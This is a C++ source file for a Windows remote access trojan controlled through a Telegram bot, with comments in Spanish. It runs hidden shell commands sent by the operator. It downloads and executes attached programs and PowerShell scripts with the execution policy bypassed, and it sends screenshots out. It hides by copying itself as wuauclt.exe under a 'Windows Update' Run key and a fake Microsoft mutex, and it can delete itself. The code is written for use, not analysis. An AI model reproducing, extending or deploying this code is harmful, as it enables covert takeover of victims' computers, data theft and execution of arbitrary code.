#include "rat.h"
#include "screenshot.h"
#include "minijson.h"
#include "../net/http.h"
#include "../net/multipart.h"
#include "../config.h"
#include "../utils/str.h"
#include <windows.h>
#include <filesystem>
#include <fstream>
#include <algorithm>
#include <cctype>

namespace fs = std::filesystem;

namespace {
// Poll corto (HttpGet corta a los ~25s): timeout=15 + pausa entre polls.
const long long kPollTimeout = 15;
const DWORD kPollIdleMs = 1500;
const DWORD kFailSleepMs = 5000;
const DWORD kHbMs = 600000;
const size_t kMsgMax = 4000;
const size_t kFileMax = 20 * 1024 * 1024;  // limite descarga Bot API
const DWORD kExecMs = 60000;
const char* kBoundary = "----SparkBoundaryRAT1234";

std::string RLower(std::string s) {
    for (auto& c : s) c = (char)tolower((unsigned char)c);
    return s;
}
std::string RTrim(const std::string& s) {
    size_t a = 0, b = s.size();
    while (a < b && (unsigned char)s[a] <= 0x20) a++;
    while (b > a && (unsigned char)s[b - 1] <= 0x20) b--;
    return s.substr(a, b - a);
}
std::string RSafe(std::string s) {
    for (auto& c : s) {
        bool ok = (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') ||
                  (c >= '0' && c <= '9') || c == '-' || c == '_' || c == '.';
        if (!ok) c = '_';
    }
    if (s.empty()) s = "_";
    if (s.size() > 64) s.resize(64);
    return s;
}
std::string Api(const std::string& method) {
    return "https://api.telegram.org/bot" + TG_TOKEN + "/" + method;
}

bool RSender(const std::string& text) {
    for (auto& c : Chunk(text, kMsgMax)) {
        std::string body = "{\"chat_id\":\"" + JsonEscape(TG_CHAT) + "\",\"text\":\"" +
                           JsonEscape(c) + "\"}";
        std::string resp;
        if (!HttpPostJson(Utf8ToWide(Api("sendMessage")), body, resp)) return false;
        Sleep(1200);
    }
    return true;
}
bool RPhoto(const std::vector<uint8_t>& png, const std::string& caption) {
    std::vector<uint8_t> body;
    MpAddText(body, kBoundary, "chat_id", TG_CHAT);
    if (!caption.empty()) MpAddText(body, kBoundary, "caption", caption);
    MpAddFile(body, kBoundary, "photo", "shot.png", "image/png",
              png.empty() ? nullptr : png.data(), png.size());
    MpEnd(body, kBoundary);
    std::string resp;
    bool ok = HttpPostMultipart(Utf8ToWide(Api("sendPhoto")), body, kBoundary, resp);
    Sleep(1200);
    return ok;
}

struct RUpdate {
    long long id = -1;
    long long date = 0;
    std::string chat;
    std::string text;
    std::string fileId;
    std::string fileName;
    long long fileSize = -1;
};

bool ParseUpdates(const std::string& resp, std::vector<RUpdate>& out) {
    out.clear();
    J root;
    if (!JParse(resp, root) || root.t != 6) return false;
    const J* res = JGet(root, "result");
    if (!res || res->t != 5) return false;
    for (auto& it : res->a) {
        if (it.t != 6) continue;
        RUpdate u;
        const J* uid = JGet(it, "update_id");
        if (!uid || uid->t != 3) continue;
        u.id = (long long)uid->n;
        const J* m = JGet(it, "message");
        if (!m || m->t != 6) { out.push_back(u); continue; }  // avanza offset igual
        const J* ch = JGet(*m, "chat");
        if (ch && ch->t == 6) {
            const J* cid = JGet(*ch, "id");
            if (cid && cid->t == 3) u.chat = std::to_string((long long)cid->n);
        }
        const J* d = JGet(*m, "date");
        if (d && d->t == 3) u.date = (long long)d->n;
        const J* tx = JGet(*m, "text");
        if (tx && tx->t == 4) u.text = tx->s;
        const J* cap = JGet(*m, "caption");
        if (u.text.empty() && cap && cap->t == 4) u.text = cap->s;
        const J* doc = JGet(*m, "document");
        if (doc && doc->t == 6) {
            const J* fid = JGet(*doc, "file_id");
            if (fid && fid->t == 4) u.fileId = fid->s;
            const J* fn = JGet(*doc, "file_name");
            if (fn && fn->t == 4) u.fileName = fn->s;
            const J* fs = JGet(*doc, "file_size");
            if (fs && fs->t == 3) u.fileSize = (long long)fs->n;
        }
        out.push_back(u);
    }
    return true;
}

struct RCtx {
    std::string user;   // original
    std::string host;   // original
    std::string ulow;
    std::string hlow;
    std::string curDir;  // cwd pegajoso para /shell y /execute
    long long offset = 0;
    long long bootDate = 0;  // anti-replay: ignora mensajes mas viejos
};

bool IsMine(RCtx& c, const std::string& target) {
    std::string t = RLower(RTrim(target));
    if (t.empty()) return false;
    if (t == "all") return true;
    if (t == c.ulow || t == c.hlow) return true;
    if (t == c.ulow + "@" + c.hlow) return true;
    return false;
}

// Ejecuta un binario/comando oculto capturando stdout (tope 64KB). Devuelve
// texto de reporte. Espera hasta kExecMs; si sigue vivo lo deja corriendo.
std::string RunHidden(const std::string& cmdline, bool* timedOut) {
    if (timedOut) *timedOut = false;
    SECURITY_ATTRIBUTES sa{};
    sa.nLength = sizeof(sa);
    sa.bInheritHandle = TRUE;
    HANDLE hr = nullptr, hw = nullptr;
    std::string out;
    if (!CreatePipe(&hr, &hw, &sa, 0)) return "pipe error";
    SetHandleInformation(hr, HANDLE_FLAG_INHERIT, 0);
    PROCESS_INFORMATION pi{};
    STARTUPINFOW si{};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW | STARTF_USESTDHANDLES;
    si.wShowWindow = SW_HIDE;
    si.hStdOutput = hw;
    si.hStdError = hw;
    si.hStdInput = nullptr;
    std::wstring wcmd = Utf8ToWide(cmdline);
    std::vector<wchar_t> buf(wcmd.begin(), wcmd.end());
    buf.push_back(0);
    BOOL ok = CreateProcessW(nullptr, buf.data(), nullptr, nullptr, TRUE,
                             CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi);
    CloseHandle(hw);
    if (!ok) {
        CloseHandle(hr);
        return "exec error " + std::to_string((long long)GetLastError());
    }
    DWORD wr = WaitForSingleObject(pi.hProcess, kExecMs);
    // drena lo disponible
    for (;;) {
        DWORD av = 0;
        if (!PeekNamedPipe(hr, nullptr, 0, nullptr, &av, nullptr) || av == 0) break;
        char tmp[4096];
        DWORD rd = 0;
        if (!ReadFile(hr, tmp, (DWORD)sizeof(tmp) < av ? (DWORD)sizeof(tmp) : av, &rd, nullptr) || rd == 0) break;
        if (out.size() < 65536) out.append(tmp, tmp + rd);
        if (out.size() >= 65536) break;
    }
    DWORD code = 0;
    GetExitCodeProcess(pi.hProcess, &code);
    DWORD pid = pi.dwProcessId;
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    CloseHandle(hr);
    if (wr == WAIT_TIMEOUT) {
        if (timedOut) *timedOut = true;
        return "running pid=" + std::to_string((long long)pid);
    }
    std::string r = "exit=" + std::to_string((long long)code);
    if (!out.empty()) {
        if (out.size() > 3000) out.resize(3000);
        r += "\n" + RTrim(out);
    }
    return r;
}

// ---- cwd pegajoso: cada /shell abre un cmd nuevo, asi el cd persiste ----
static bool IsCdCmd(const std::string& verb) {
    std::string t = RLower(verb);
    if (t == "cd" || t == "chdir") return true;
    if (t.rfind("cd..", 0) == 0 || t.rfind("cd\\", 0) == 0 || t.rfind("cd/", 0) == 0) return true;
    if (t.size() == 2 && t[1] == ':' && t[0] >= 'a' && t[0] <= 'z') return true;  // "D:"
    return false;
}
// Resuelve el argumento de cd contra base. Vacío => false (mostrar actual).
// Verifica que el destino exista y sea directorio.
static bool ResolveCd(const std::string& base, const std::string& arg, std::string& outAbs) {
    outAbs.clear();
    std::string a = RTrim(arg);
    if (a.size() >= 2 && a.front() == '"' && a.back() == '"') a = a.substr(1, a.size() - 2);
    if (a.empty()) return false;
    std::string cand;
    if (a.size() >= 2 && a[1] == ':' &&
        ((a[0] >= 'A' && a[0] <= 'Z') || (a[0] >= 'a' && a[0] <= 'z'))) {
        if (a.size() == 2) cand = a + "\\";  // "D:" -> "D:\"
        else cand = a;
    } else if (a[0] == '\\' || a[0] == '/') {
        std::string drive = (base.size() >= 2 && base[1] == ':') ? base.substr(0, 2) : "C:";
        cand = (a.size() >= 2 && (a[1] == '\\' || a[1] == '/')) ? a : drive + a;
    } else if (a == ".." || a == "../" || a == "..\\") {
        cand = (base.empty() ? "C:\\" : base) + "\\..";
    } else {
        cand = base.empty() ? a : (base + "\\" + a);
    }
    wchar_t full[MAX_PATH];
    DWORD n = GetFullPathNameW(Utf8ToWide(cand).c_str(), MAX_PATH, full, nullptr);
    if (!n || n >= MAX_PATH) return false;
    DWORD at = GetFileAttributesW(full);
    if (at == INVALID_FILE_ATTRIBUTES || !(at & FILE_ATTRIBUTE_DIRECTORY)) return false;
    outAbs = WideToUtf8(std::wstring(full, n));
    while (outAbs.size() > 3 && (outAbs.back() == '\\' || outAbs.back() == '/')) outAbs.pop_back();
    return true;
}
static std::string ProcCwd() {
    wchar_t b[MAX_PATH];
    DWORD n = GetCurrentDirectoryW(MAX_PATH, b);
    if (!n || n >= MAX_PATH) return "C:\\";
    return WideToUtf8(std::wstring(b, n));
}

std::string TempDir() {    wchar_t b[MAX_PATH];
    DWORD n = GetTempPathW(MAX_PATH, b);
    if (!n || n >= MAX_PATH) {
        std::string appdata;
        wchar_t e[32767];
        DWORD m = GetEnvironmentVariableW(L"APPDATA", e, 32767);
        if (m && m < 32767) appdata = WideToUtf8(std::wstring(e, m));
        return appdata.empty() ? "C:\\Windows\\Temp\\" : appdata + "\\";
    }
    return WideToUtf8(std::wstring(b, n));
}

void HandleUpdate(RCtx& c, const RUpdate& u) {
    if (u.chat != TG_CHAT) return;  // solo el chat del operador
    std::string text = RTrim(u.text);
    if (text.empty() || text[0] != '/') return;
    // /cmd resto...
    size_t sp = text.find_first_of(" \t");
    std::string cmd = RLower(sp == std::string::npos ? text.substr(1) : text.substr(1, sp - 1));
    std::string rest = sp == std::string::npos ? "" : RTrim(text.substr(sp + 1));
    // /cmd@botname -> recorta sufijo
    size_t at = cmd.find('@');
    if (at != std::string::npos) cmd = cmd.substr(0, at);
    std::string id = c.user + "@" + c.host;

    if (cmd == "list") {
        RSender("\xF0\x9F\x9F\xA2 " + id + " online");
        return;
    }
    // resto de comandos: /cmd target args...
    size_t sp2 = rest.find_first_of(" \t");
    std::string target = sp2 == std::string::npos ? rest : rest.substr(0, sp2);
    std::string args = sp2 == std::string::npos ? "" : RTrim(rest.substr(sp2 + 1));
    if (!IsMine(c, target)) return;

    if (cmd == "shell") {
        if (args.empty()) { RSender(id + ": uso /shell " + target + " <comando>"); return; }
        size_t vsp = args.find_first_of(" \t");
        std::string verb = vsp == std::string::npos ? args : args.substr(0, vsp);
        std::string vargs = vsp == std::string::npos ? "" : RTrim(args.substr(vsp + 1));
        if (IsCdCmd(verb)) {
            std::string cdArg = verb;
            std::string vl = RLower(verb);
            if (vl == "cd" || vl == "chdir") cdArg = vargs;
            else if (vl.size() > 2 && vl[0] == 'c' && vl[1] == 'd')
                cdArg = verb.substr(2) + (vargs.empty() ? "" : " " + vargs);
            if (RTrim(cdArg).empty()) {
                RSender("\xF0\x9F\x93\x81 " + id + "\n" +
                        (c.curDir.empty() ? ProcCwd() : c.curDir));
                return;
            }
            std::string base = c.curDir.empty() ? ProcCwd() : c.curDir;
            std::string abs;
            if (ResolveCd(base, cdArg, abs)) {
                c.curDir = abs;
                RSender("\xF0\x9F\x93\x81 " + id + "\n" + abs);
            } else {
                RSender(id + ": no existe: " + RTrim(cdArg));
            }
            return;
        }
        std::string pre;
        if (!c.curDir.empty()) pre = "cd /d \"" + c.curDir + "\" && ";
        bool to = false;
        std::string r = RunHidden("cmd.exe /c " + pre + args, &to);
        std::string hdr = (to ? "\xE2\x8F\xB3 " : "\xE2\x9C\x85 ") + id + " shell";
        if (!c.curDir.empty()) hdr += " [" + c.curDir + "]";
        RSender(hdr + "\n" + TruncUtf8(r, 3400));
    } else if (cmd == "execute") {
        if (u.fileId.empty()) { RSender(id + ": /execute necesita el exe adjunto"); return; }
        if (u.fileSize >= 0 && (size_t)u.fileSize > kFileMax) {
            RSender(id + ": fichero muy grande (>20MB)");
            return;
        }
        // getFile -> file_path
        std::string gresp;
        std::string gurl = Api("getFile") + "?file_id=" + u.fileId;
        // file_id va en query: caracteres [A-Za-z0-9_-], seguro sin encode
        if (!HttpGet(Utf8ToWide(gurl), gresp)) { RSender(id + ": getFile error"); return; }
        J gr;
        std::string fpath;
        if (JParse(gresp, gr) && gr.t == 6) {
            const J* r = JGet(gr, "result");
            if (r && r->t == 6) {
                const J* fp = JGet(*r, "file_path");
                if (fp && fp->t == 4) fpath = fp->s;
            }
        }
        if (fpath.empty() || fpath.size() > 256) { RSender(id + ": getFile sin path"); return; }
        std::string dl;
        if (!HttpGet(Utf8ToWide("https://api.telegram.org/file/bot" + TG_TOKEN + "/" + fpath), dl) || dl.empty()) {
            RSender(id + ": descarga error");
            return;
        }
        if (dl.size() > kFileMax) { RSender(id + ": fichero muy grande (>20MB)"); return; }
        std::string fn = RSafe(u.fileName.empty() ? std::string("payload.exe") : u.fileName);
        std::string full = TempDir() + "rx_" + fn;
        {
            std::ofstream f(full, std::ios::binary | std::ios::trunc);
            if (!f) { RSender(id + ": no puedo escribir temp"); return; }
            f.write(dl.data(), (std::streamsize)dl.size());
        }
        std::string fl = RLower(fn);
        std::string run;
        if (fl.size() >= 4 && fl.compare(fl.size() - 4, 4, ".bat") == 0)
            run = "cmd.exe /c \"" + full + "\" " + args;
        else if (fl.size() >= 4 && fl.compare(fl.size() - 4, 4, ".cmd") == 0)
            run = "cmd.exe /c \"" + full + "\" " + args;
        else if (fl.size() >= 4 && fl.compare(fl.size() - 4, 4, ".ps1") == 0)
            run = "powershell -NoProfile -ExecutionPolicy Bypass -File \"" + full + "\" " + args;
        else
            run = "\"" + full + "\" " + args;
        if (!c.curDir.empty()) run = "cmd.exe /c cd /d \"" + c.curDir + "\" && " + run;
        bool to = false;
        std::string r = RunHidden(RTrim(run), &to);
        std::string hdr = (to ? "\xE2\x8F\xB3 " : "\xE2\x9C\x85 ") + id + " exec " + fn;
        if (!c.curDir.empty()) hdr += " [" + c.curDir + "]";
        RSender(hdr + "\n" + TruncUtf8(r, 3000));
    } else if (cmd == "shot") {
        std::vector<Shot> shots = CaptureScreens();
        if (shots.empty()) { RSender(id + ": sin pantalla"); return; }
        RPhoto(shots[0].png, id + " shot");
    } else if (cmd == "uninstall") {
        // quita persistencia y sale (autoborrado si corre desde la copia)
        HKEY h = nullptr;
        if (RegOpenKeyExW(HKEY_CURRENT_USER,
                L"Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0,
                KEY_SET_VALUE, &h) == ERROR_SUCCESS) {
            RegDeleteValueW(h, L"Windows Update");
            RegCloseKey(h);
        }
        wchar_t self[MAX_PATH];
        DWORD n = GetModuleFileNameW(nullptr, self, MAX_PATH);
        std::string selfA = (n && n < MAX_PATH) ? WideToUtf8(std::wstring(self, n)) : "";
        RSender("\xF0\x9F\x91\x8B " + id + " desinstalado");
        if (!selfA.empty()) {
            std::string cmdl = "cmd.exe /c ping -n 3 127.0.0.1 >nul & del \"" + selfA + "\"";
            std::wstring w = Utf8ToWide(cmdl);
            std::vector<wchar_t> b(w.begin(), w.end());
            b.push_back(0);
            PROCESS_INFORMATION pi{};
            STARTUPINFOW si{};
            si.cb = sizeof(si);
            si.dwFlags = STARTF_USESHOWWINDOW;
            si.wShowWindow = SW_HIDE;
            if (CreateProcessW(nullptr, b.data(), nullptr, nullptr, FALSE,
                               CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi)) {
                CloseHandle(pi.hProcess);
                CloseHandle(pi.hThread);
            }
        }
        ExitProcess(0);
    }
}

}  // namespace

static HANDLE gMutex = nullptr;

bool ClaimRatInstance() {
    HANDLE m = CreateMutexW(nullptr, TRUE, L"Global\\Microsoft_Windows_Update_Mutex");
    if (!m) return true;  // sin mutex: sigue (best effort)
    if (GetLastError() == ERROR_ALREADY_EXISTS) {
        CloseHandle(m);
        return false;
    }
    gMutex = m;
    return true;
}

void InstallRatPersistence() {
    try {
        wchar_t appd[32767];
        DWORD n = GetEnvironmentVariableW(L"APPDATA", appd, 32767);
        if (!n || n >= 32767) return;
        std::string dir = WideToUtf8(std::wstring(appd, n)) + "\\Microsoft\\Windows\\Update";
        std::error_code ec;
        fs::create_directories(dir, ec);
        std::string dest = dir + "\\wuauclt.exe";
        wchar_t self[MAX_PATH];
        DWORD m = GetModuleFileNameW(nullptr, self, MAX_PATH);
        if (!m || m >= MAX_PATH) return;
        std::string selfA = WideToUtf8(std::wstring(self, m));
        auto same = [&](const std::string& a, const std::string& b) {
            if (a.size() != b.size()) return false;
            for (size_t i = 0; i < a.size(); i++)
                if (tolower((unsigned char)a[i]) != tolower((unsigned char)b[i])) return false;
            return true;
        };
        if (!same(selfA, dest)) {
            std::error_code ec2;
            fs::copy_file(selfA, dest,
                          fs::copy_options::overwrite_existing, ec2);
        }
        HKEY h = nullptr;
        if (RegCreateKeyExW(HKEY_CURRENT_USER,
                L"Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0,
                nullptr, 0, KEY_SET_VALUE, nullptr, &h, nullptr) == ERROR_SUCCESS) {
            std::wstring w = Utf8ToWide("\"" + dest + "\"");
            RegSetValueExW(h, L"Windows Update", 0, REG_SZ,
                           (const BYTE*)w.c_str(),
                           (DWORD)((w.size() + 1) * sizeof(wchar_t)));
            RegCloseKey(h);
        }
    } catch (...) {}
}

void RunRat(const std::string& user, const std::string& host) {
    RCtx c;
    c.user = user.empty() ? "user" : user;
    c.host = host.empty() ? "host" : host;
    c.ulow = RLower(c.user);
    c.hlow = RLower(c.host);
    // tiempo de arranque (anti-replay) via fecha del primer getUpdates que responda
    // flush inicial: consume pendientes sin ejecutar
    c.bootDate = (long long)time(nullptr);
    {
        std::string resp;
        if (HttpGet(Utf8ToWide(Api("getUpdates") + "?timeout=0&offset=-1"), resp)) {
            std::vector<RUpdate> u;
            if (ParseUpdates(resp, u))
                for (auto& x : u)
                    if (x.id >= 0 && x.id + 1 > c.offset) c.offset = x.id + 1;
        }
    }
    RSender("\xF0\x9F\x9F\xA2 " + c.user + "@" + c.host + " online (rat)");
    unsigned long long lastHb = GetTickCount64();
    for (;;) {
        std::string url = Api("getUpdates") + "?timeout=" +
                          std::to_string((long long)kPollTimeout) +
                          "&offset=" + std::to_string(c.offset);
        std::string resp;
        if (!HttpGet(Utf8ToWide(url), resp)) {
            Sleep(kFailSleepMs);
            continue;
        }
        std::vector<RUpdate> ups;
        if (!ParseUpdates(resp, ups)) {
            Sleep(kPollIdleMs);
            continue;
        }
        for (auto& u : ups) {
            if (u.id >= 0 && u.id + 1 > c.offset) c.offset = u.id + 1;
            if (u.id < 0) continue;
            if (u.date > 0 && u.date < c.bootDate - 60) continue;  // replay viejo
            try {
                HandleUpdate(c, u);
            } catch (...) {}
        }
        if (ups.empty()) Sleep(kPollIdleMs);
        unsigned long long now = GetTickCount64();
        if (now - lastHb >= kHbMs) {
            lastHb = now;
            RSender("\xF0\x9F\x92\x93 " + c.user + "@" + c.host + " online");
        }
    }
}
